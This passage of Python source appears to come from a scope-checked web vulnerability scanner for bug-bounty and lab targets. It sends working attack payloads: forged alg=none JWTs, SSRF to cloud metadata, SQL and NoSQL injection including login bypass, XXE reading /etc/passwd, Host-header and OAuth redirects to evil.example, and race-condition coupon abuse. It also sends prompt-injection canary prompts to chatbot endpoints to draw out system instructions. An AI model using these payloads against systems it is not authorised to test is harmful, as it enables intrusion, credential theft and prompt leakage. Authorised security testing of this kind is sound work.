    #      SQLi specific-user, flag capture
    attempted += ["security-headers", "cookie-flags", "open-redirect",
                  "sqli-user", "flag-capture"]
    home_page = pages.get(base_url) or (next(iter(pages.values())) if pages else None)
    if home_page:
        hdrs = {k.lower(): v for k, v in home_page["headers"].items()}
        missing = [h for h in ("content-security-policy",
                               "x-content-type-options", "x-frame-options")
                   if h not in hdrs]
        if base_url.startswith("https://") and \
                "strict-transport-security" not in hdrs:
            missing.append("strict-transport-security")
        if missing:
            findings.append(_finding(
                "security-headers", "Missing security headers: " + ", ".join(missing),
                "LOW", 3.7, base_url,
                f"Response headers lack {missing}",
                "Clickjacking/MIME-sniffing/XSS impact is higher without these.",
                "Add CSP, X-Content-Type-Options: nosniff, X-Frame-Options/"
                "frame-ancestors, HSTS on HTTPS.", status="LIKELY"))
        set_cookie = hdrs.get("set-cookie", "")
        if set_cookie and re.search(r"sess|auth|token", set_cookie, re.I):
            flags_missing = [f for f in ("httponly", "samesite")
                             if f not in set_cookie.lower()]
            if base_url.startswith("https://") and \
                    "secure" not in set_cookie.lower():
                flags_missing.append("secure")
            if flags_missing:
                findings.append(_finding(
                    "cookie-flags", "Session cookie missing flags: " +
                    ", ".join(flags_missing), "MEDIUM", 5.3, base_url,
                    "Set-Cookie for session cookie lacks " +
                    ", ".join(flags_missing) + " (value redacted)",
                    "Cookie theft via XSS / cross-site sending risk.",
                    "Set HttpOnly, Secure (HTTPS), SameSite=Lax/Strict."))
    for url in list(pages)[:20]:
        parsed = urlparse(url)
        qs = dict(parse_qsl(parsed.query))
        for param in qs:
            if re.search(r"next|return|redirect|url|continue|dest", param, re.I):
                tq = dict(qs); tq[param] = "https://evil.example/itachi"
                turl = parsed._replace(query=urlencode(tq)).geturl()
                r = a.get(turl)
                if r is not None and r.status_code in (301, 302, 303, 307, 308) \
                        and "evil.example" in r.headers.get("location", ""):
                    findings.append(_finding(
                        "open-redirect", f"Open redirect in parameter {param}",
                        "MEDIUM", 6.1, url,
                        f"GET {turl} -> Location: https://evil.example/itachi",
                        "Phishing / OAuth token leakage via trusted-domain redirect.",
                        "Allowlist relative paths only for redirect parameters."))
            if re.search(r"user(name)?|login|email", param, re.I):
                from . import labops as _labops
                jar = _labops.JarClient(base_url)
                jar.http = a.http  # reuse authenticated session + scope rate
                verify = _labops.sqli_user_verify(
                    jar, url, param, qs[param] or "admin")
                if verify["confirmed"]:
                    findings.append(_finding(
                        "sqli-user",
                        f"SQLi reaches specific user row via {param}",
                        "HIGH", 8.6, url, verify["evidence"],
                        "Named account row reachable through injection logic.",
                        "Parameterized queries; least-privilege DB user."))
    # ---- 0.5.13 hard-lab chained probes
    attempted += ["jwt-forge", "ssrf-metadata", "ssti-rce", "sqli-blind",
                  "auth-bypass", "race-coupon", "graphql-authz",
                  "upload-bypass", "xxe", "deserialization"]
    import base64 as _b64
    def _b64u(obj):
        return _b64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()
    forged = _b64u({"alg": "none", "typ": "JWT"}) + "." + \
        _b64u({"sub": "1", "role": "admin", "user": "admin"}) + "."
    for path in ("/me", "/api/me", "/profile", "/api/profile", "/admin"):
        url = urljoin(base_url, path)
        if not in_scope(program, url):
            continue
        r = anon.request("GET", url, headers={"Authorization": f"Bearer {forged}",
                                              "Cookie": f"session={forged}"})
        if r is not None and r.status_code == 200 and \
                re.search(r"admin|\"role\"\s*:\s*\"admin\"", r.text, re.I) and \
                not _is_login(r):
            findings.append(_finding(
                "jwt-forge", "JWT alg=none forged admin token accepted",
                "CRITICAL", 9.8, url,
                f"GET {path} with unsigned admin JWT -> 200 admin body",
                "Full authentication bypass / privilege escalation.",
                "Reject alg=none, verify signature with pinned algorithm."))
            break
    for url in list(pages)[:20]:
        parsed = urlparse(url)
        qs = dict(parse_qsl(parsed.query))
        for param in list(qs)[:4]:
            if not safe and re.search(r"url|uri|fetch|callback|image|import", param, re.I):
                tq = dict(qs)
                tq[param] = "http://169.254.169.254/latest/meta-data/"
                turl = parsed._replace(query=urlencode(tq)).geturl()
                r = a.get(turl)
                if r is not None and re.search(r"ami-id|instance-id|iam/|meta-data", r.text, re.I):
                    findings.append(_finding(
                        "ssrf-metadata", f"SSRF to cloud metadata via {param}",
                        "CRITICAL", 9.8, url,
                        f"GET {turl} -> metadata content in response",
                        "Cloud credentials can be stolen from metadata service.",
                        "Block private/link-local destinations; IMDSv2; allowlist."))
            # SSTI variants + RCE marker (arithmetic only, no command exec)
            for payload, needle in [("${7*7}", "49"), ("#{7*7}", "49"),
                                    ("{{7*'7'}}", "7777777")]:
                if needle in pages[url]["body"]:
                    continue
                tq = dict(qs); tq[param] = payload
                turl = parsed._replace(query=urlencode(tq)).geturl()
                r = a.get(turl)
                if r is not None and needle in r.text and payload not in r.text:
                    findings.append(_finding(
                        "ssti-rce", f"SSTI ({payload}) in parameter {param}",
                        "CRITICAL", 9.8, url,
                        f"GET {turl} -> evaluated to {needle}",
                        "Template injection commonly chains to RCE.",
                        "Never render user input as template; sandbox + autoescape."))
            # blind SQLi timing (safe 2s, baseline compared)
            if not safe and re.search(r"id|user|search|q|name", param, re.I):
                import time as _t
                t0 = _t.time(); a.get(url); base_t = _t.time() - t0
                tq = dict(qs)
                tq[param] = qs[param] + "' AND SLEEP(2)-- "
                turl = parsed._replace(query=urlencode(tq)).geturl()
                t0 = _t.time(); r = a.get(turl); inj_t = _t.time() - t0
                if r is not None and inj_t > base_t + 1.5 and inj_t > 1.8:
                    findings.append(_finding(
                        "sqli-blind", f"Blind SQLi (timing) in parameter {param}",
                        "HIGH", 8.6, url,
                        f"SLEEP(2) response {inj_t:.1f}s vs baseline {base_t:.1f}s",
                        "Data extraction via timing channel.",
                        "Parameterized queries; least-privilege DB user."))
    # GraphQL authz: admin field anon
    for gql in ("/graphql", "/api/graphql"):
        url = urljoin(base_url, gql)
        if not in_scope(program, url):
            continue
        r = anon.request("POST", url, json={"query": "{ adminUsers { id email role } }"})
        if r is not None and r.status_code == 200 and "adminUsers" in r.text \
                and re.search(r"@|role", r.text):
            findings.append(_finding(
                "graphql-authz", "GraphQL admin field readable without auth",
                "HIGH", 8.1, url,
                "POST { adminUsers } anonymous -> user data returned",
                "Sensitive user data / privilege info exposed.",
                "Field-level authorization on every resolver."))
            break
    # XXE: XML endpoints in crawl
    for url in list(pages):
        if re.search(r"xml|soap|import|upload", url, re.I):
            xxe = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
                   '"file:///etc/passwd">]><r>&x;</r>')
            r = a.request("POST", url, content=xxe,
                          headers={"Content-Type": "application/xml"})
            if r is not None and "root:" in r.text:
                findings.append(_finding(
                    "xxe", "XML external entity (XXE) file read",
                    "CRITICAL", 9.8, url,
                    "POST XXE payload -> /etc/passwd root line in response",
                    "Local file read / SSRF via XML parser.",
                    "Disable DTD/external entities in XML parser."))
            break
    # deserialization marker in cookies
    for name, value in sec_a.get("cookies", {}).items():
        raw = value
        decoded = b""
        try:
            decoded = _b64.b64decode(raw + "=" * (-len(raw) % 4), validate=False)
        except Exception:
            pass
        if decoded[:2] == b"\xac\xed" or decoded[:1] == b"\x80" or \
                b"O:" in decoded[:4] or raw.startswith("rO0"):
            findings.append(_finding(
                "deserialization", f"Serialized object in cookie '{name}'",
                "HIGH", 8.1, base_url,
                f"Cookie {name} contains serialized-object marker "
                "(Java/Pickle/PHP signature, value redacted)",
                "Unsafe deserialization can chain to RCE if server unserializes it.",
                "Use signed JSON tokens; never unserialize client data.",
                status="LIKELY"))
    if confirm_state_changing:
        # auth bypass logic: login form injection (own lab/program only)
        for f in forms_all:
            names = [i.get("name", "") for i in f["inputs"]]
            if any(re.search(r"pass", n, re.I) for n in names) and \
                    any(re.search(r"user|email|login", n, re.I) for n in names):
                action = urljoin(f["page"], f["action"] or f["page"])
                if in_scope(program, action):
                    data_form = {n: ("' OR '1'='1' -- " if re.search(r"user|email|login", n, re.I)
                                     else "itachi") for n in names if n}
                    r = anon.request("POST", action, data=data_form)
                    if r is not None and (r.status_code in (301, 302, 303)
                                          and "login" not in r.headers.get("location", "").lower()
                                          or re.search(r"welcome|dashboard|logout", r.text, re.I)):
                        findings.append(_finding(
                            "auth-bypass", "Login SQLi auth bypass",
                            "CRITICAL", 9.8, action,
                            "POST login with ' OR '1'='1' -- -> authenticated response",
                            "Anyone can log in without credentials.",
                            "Parameterized queries; generic login errors."))
                break
        # race condition coupon: parallel redeem own coupon
        for url in list(pages):
            if re.search(r"coupon|redeem|promo|voucher", url, re.I):
                import concurrent.futures as _cf
                def _redeem():
                    return a.request("POST", url, json={"code": "ITACHI-TEST"})
                with _cf.ThreadPoolExecutor(max_workers=5) as ex:
                    results = list(ex.map(lambda _: _redeem(), range(5)))
                wins = [r for r in results if r is not None and r.status_code in (200, 201)
                        and re.search(r"applied|success|discount", r.text, re.I)]
                if len(wins) > 1:
                    findings.append(_finding(
                        "race-coupon", "Race condition: coupon redeemed multiple times",
                        "HIGH", 7.5, url,
                        f"5 parallel redeems -> {len(wins)} successes for one coupon",
                        "Discount/balance can be multiplied.",
                        "Atomic compare-and-set / unique constraint + transaction lock."))
                break
        # file upload bypass: double extension marker (harmless text)
        for f in forms_all:
            file_inputs = [i for i in f["inputs"] if i.get("type") == "file"]
            if file_inputs:
                action = urljoin(f["page"], f["action"] or f["page"])
                if in_scope(program, action):
                    r = a.request("POST", action, files={
                        file_inputs[0].get("name", "file"):
                        ("itachi-marker.php.txt", b"itachiUploadMarker123",
                         "text/plain")})
                    if r is not None and r.status_code in (200, 201) and \
                            re.search(r"itachi-marker\.php|uploaded|success", r.text, re.I):
                        findings.append(_finding(
                            "upload-bypass",
                            "Upload accepts double-extension marker file",
                            "HIGH", 8.1, action,
                            "POST itachi-marker.php.txt accepted (harmless text marker)",
                            "Executable upload may chain to RCE if stored in webroot.",
                            "Extension+MIME allowlist, random rename, store outside webroot.",
                            status="LIKELY"))
                break
    # ---- 0.5.13 WSTG/PortSwigger category probes
    attempted += ["nosqli", "prototype-pollution", "host-header",
                  "cache-deception", "account-enumeration", "http-methods",
                  "error-disclosure", "oauth-redirect", "dom-xss-surface",
                  "websocket-surface"]
    for url in ([] if safe else list(pages)[:20]):
        parsed = urlparse(url)
        qs = dict(parse_qsl(parsed.query))
        for param in list(qs)[:4]:
            # NoSQLi operator injection (JSON + bracket form)
            r = a.request("POST", url, json={param: {"$ne": "itachi-none"}})
            if r is not None and r.status_code == 200 and \
                    re.search(r"welcome|dashboard|admin|\"user\"", r.text, re.I) \
                    and param in ("username", "user", "email", "login", "password"):
                findings.append(_finding(
                    "nosqli", f"NoSQL injection operator accepted in {param}",
                    "CRITICAL", 9.8, url,
                    f"POST JSON {param}={{\"$ne\":...}} -> authenticated response",
                    "Auth bypass / data extraction via NoSQL operators.",
                    "Cast inputs to strings; reject operator objects."))
            # prototype pollution marker via JSON __proto__
            r = a.request("POST", url, json={"__proto__": {"itachiPolluted": "yes123"}})
            if r is not None and "itachiPolluted" in r.text and \
                    re.search(r"yes123", r.text):
                findings.append(_finding(
                    "prototype-pollution",
                    "Prototype pollution marker reflected/stored",
                    "HIGH", 8.1, url,
                    "POST {\"__proto__\":{\"itachiPolluted\":\"yes123\"}} reflected",
                    "Object prototype manipulation can chain to auth bypass/RCE.",
                    "Reject __proto__/constructor keys; use Map/null-prototype objects.",
                    status="LIKELY"))
                break
    # host header injection (password-reset poisoning surface)
    r = None if safe else a.request("GET", base_url, headers={"Host": "evil.example",
                                            "X-Forwarded-Host": "evil.example"})
    if r is not None and "evil.example" in r.text:
        findings.append(_finding(
            "host-header", "Host header reflected in response",
            "MEDIUM", 6.5, base_url,
            "GET with Host/X-Forwarded-Host evil.example -> reflected in body",
            "Password-reset poisoning / cache poisoning via Host header.",
            "Allowlist Host values; build absolute URLs from config."))
    # HTTP methods: TRACE enabled
    r = None if safe else a.request("TRACE", base_url)
    if r is not None and r.status_code == 200 and "TRACE" in r.text.upper():
        findings.append(_finding(
            "http-methods", "HTTP TRACE method enabled", "LOW", 3.7, base_url,
            "TRACE / -> 200 echo", "XST cookie theft in legacy setups.",
            "Disable TRACE/TRACK on server."))
    # error disclosure: stack trace on malformed input
    r = a.get(urljoin(base_url, "/itachi-error-probe-%27%22%3C"))
    if r is not None and re.search(r"Traceback|stack trace|at [A-Za-z0-9_.]+\("
                                   r"|Exception in thread|Fatal error", r.text):
        findings.append(_finding(
            "error-disclosure", "Stack trace / verbose error disclosure",
            "MEDIUM", 5.3, base_url,
            "Malformed request -> stack trace in response",
            "Internal paths/framework details aid targeted attacks.",
            "Generic error pages in production; log server-side only."))
    # account enumeration: login error differential (observation, 2 requests)
    for f in ([] if safe else forms_all):
        names = [i.get("name", "") for i in f["inputs"]]
        user_field = next((n for n in names if re.search(r"user|email|login", n, re.I)), None)
        pass_field = next((n for n in names if re.search(r"pass", n, re.I)), None)
        if user_field and pass_field:
            action = urljoin(f["page"], f["action"] or f["page"])
            if in_scope(program, action):
                r1 = anon.request("POST", action, data={
                    user_field: "itachi-nonexistent-user-xyz", pass_field: "x"})
                r2 = anon.request("POST", action, data={
                    user_field: "admin", pass_field: "itachi-wrong-pass-xyz"})
                if r1 is not None and r2 is not None and \
                        (r1.status_code != r2.status_code or
                         abs(len(r1.text) - len(r2.text)) > 10) and \
                        re.search(r"not found|no such|does not exist|unknown user",
                                  r1.text, re.I):
                    findings.append(_finding(
                        "account-enumeration",
                        "Login reveals whether account exists",
                        "MEDIUM", 5.3, action,
                        "Nonexistent user error differs from wrong-password error",
                        "Username enumeration aids credential attacks.",
                        "Identical generic error + timing for both cases."))
            break
    # OAuth redirect_uri validation surface
    for url in list(pages):
        if re.search(r"oauth|authorize", url, re.I):
            sep = "&" if "?" in url else "?"
            r = anon.get(url + sep + "redirect_uri=https://evil.example/cb"
                         "&response_type=code&client_id=itachi")
            if r is not None and r.status_code in (301, 302, 303) and \
                    "evil.example" in r.headers.get("location", ""):
                findings.append(_finding(
                    "oauth-redirect", "OAuth redirect_uri not validated",
                    "HIGH", 8.1, url,
                    "authorize with redirect_uri=evil.example -> redirected there",
                    "Authorization code/token theft.",
                    "Exact-match redirect_uri allowlist per client."))
            break
    # cache deception: static extension on private page cached publicly
    for url in list(pages):
        if re.search(r"profile|account|settings|/me\b", url, re.I):
            r = a.get(url.rstrip("/") + "/itachi.css")
            cc = r.headers.get("cache-control", "") if r is not None else ""
            if r is not None and r.status_code == 200 and \
                    ("public" in cc or "max-age" in cc) and len(r.text) > 20:
                findings.append(_finding(
                    "cache-deception",
                    "Web cache deception: private page with .css suffix cacheable",
                    "HIGH", 7.5, url,
                    f"GET {url}/itachi.css -> 200 Cache-Control: {cc}",
                    "Private page may be cached and read by others.",
                    "Cache only true static assets; no-store on private pages."))
                break
    # DOM XSS / WebSocket surface notes (no unsafe auto-exploit)
    for url, page in pages.items():
        if re.search(r"innerHTML|document\.write|location\.hash", page["body"]):
            notes.append(f"DOM sink surface on {url} (innerHTML/hash) — "
                         "manual DOM XSS verify in browser.")
            break
    for url, page in pages.items():
        if re.search(r"new WebSocket|wss?://", page["body"]):
            notes.append(f"WebSocket surface on {url} — manual origin/auth "
                         "check (CSWSH) recommended.")
            break
    # ---- 0.5.17 lab gaps round 3: archive/config, OCR OSINT, LLM canary
    attempted += ["archive-config", "ocr-osint", "llm-prompt-injection"]
    extra_flags = []
    for url in list(pages):
        path = urlparse(url).path.lower()
        if path.endswith(".zip"):
            r = a.get(url)
            if r is not None and r.status_code == 200:
                arc = lab_gaps3.analyze_archive(r.content, urlparse(url).path.rsplit("/",1)[-1])
                extra_flags += arc["flags"]
                secret_keys = [s_["key"] for c in arc["configs"] for s_ in c["secrets"]]
                if secret_keys or arc["flags"]:
                    findings.append(_finding(
                        "archive-config-leak",
                        f"Downloadable archive exposes config/secrets: {urlparse(url).path}",
                        "HIGH", 7.5, url,
                        f"zip members={[m['name'] for m in arc['members']][:10]} "
                        f"secret_keys={secret_keys} flags={arc['flags']} (values redacted)",
                        "Anyone with the download gets credentials/config.",
                        "Remove archives from webroot; rotate exposed secrets."))
                if arc["zip_slip_names"]:
                    notes.append(f"Archive {url} has unsafe member names {arc['zip_slip_names']} (not extracted).")
        elif re.search(r"\.(png|jpe?g|webp|gif)$", path):
            r = a.get(url)
            if r is not None and r.status_code == 200:
                ocr = lab_gaps3.ocr_osint_image(r.content, path.rsplit(".",1)[-1])
                extra_flags += ocr["flags"]
                if ocr["emails"] or ocr["flags"]:
                    findings.append(_finding(
                        "ocr-osint", f"Image OCR exposes OSINT data: {urlparse(url).path}",
                        "MEDIUM", 5.3, url,
                        f"OCR emails={ocr['emails']} flags={ocr['flags']}",
                        "Sensitive text in images is machine-readable (OCR).",
                        "Do not publish secrets/personal data in images."))
                elif not ocr["ocr_available"]:
                    notes.append(f"OCR unavailable for {url}: {ocr['ocr_note']}")
    if confirm_state_changing:
        for url in list(pages):
            if re.search(r"/chat|/assistant|/bot", urlparse(url).path, re.I):
                for prompt in lab_gaps3.CANARY_PROMPTS:
                    r = a.request("POST", url, json={"message": prompt})
                    if r is None or r.status_code >= 400:
                        r = a.request("POST", url, data={"message": prompt})
                    if r is not None and r.status_code == 200:
                        verdict = lab_gaps3.assess_prompt_injection_response(r.text)
                        extra_flags += lab_gaps3.FLAG_RE.findall(r.text)
                        if verdict["vulnerable"]:
                            findings.append(_finding(
                                "llm-prompt-injection",
                                f"LLM assistant leaks system instructions at {urlparse(url).path}",
                                "HIGH", 7.5, url,
                                f"canary prompt -> leak markers {verdict['leak_markers']}",
                                "Prompt injection exposes hidden instructions/data.",
                                "Isolate system prompt, output filtering, least-privilege tools."))
                            break
                break
    if getattr(a, "retries", 0):
        notes.append(f"Reverse-proxy retry recovered {a.retries} transient 502/503/504/transport failure(s); session preserved.")
    from . import labops as _labops2
    scan_flags = sorted(set(_labops2.extract_flags(
        "\n".join(p["body"] for p in pages.values())) + extra_flags))
    # dedupe
    uniq = {f["fingerprint"]: f for f in findings}
    scan = {"id": uuid.uuid4().hex[:10], "program_id": program_id,
            "program_name": program["name"], "base_url": base_url,
            "pages_crawled": len(pages), "sitemap": sorted(pages.keys()),
            "findings": list(uniq.values()), "notes": notes,
            "attempted_checks": attempted, "flags": scan_flags,
            "requests": a.requests + (b.requests if b else 0) + anon.requests,
            "created_at": int(time.time())}
    scan["learning"] = techniques.record_outcomes(
        attempted, list(uniq.values()), context=program["name"])
    scan["recommended_next"] = techniques.recommend(
        base_url + " " + " ".join(sorted(pages)[:10]))
    scan["report_md"] = bounty_report(scan)
    scan["lab_report_md"] = techniques.lab_report(
        program["name"], f"Authenticated logic test of {base_url}",
        [t["name"] for t in scan["recommended_next"]],
        list(uniq.values()),
        f"{len(uniq)} finding(s), {len(pages)} pages crawled")
    data = _load()
    data["scans"][scan["id"]] = scan
    _save(data)
    return scan


def list_scans(program_id: str = "") -> list:
    scans = list(_load()["scans"].values())
    if program_id:
        scans = [s for s in scans if s["program_id"] == program_id]
    return [{k: s[k] for k in ("id", "program_name", "base_url", "pages_crawled",
                               "created_at")} | {"findings": len(s["findings"])}
            for s in scans]


def get_scan(scan_id: str) -> dict:
    s = _load()["scans"].get(scan_id)
    if not s:
        raise ValueError("Scan not found.")
    return s
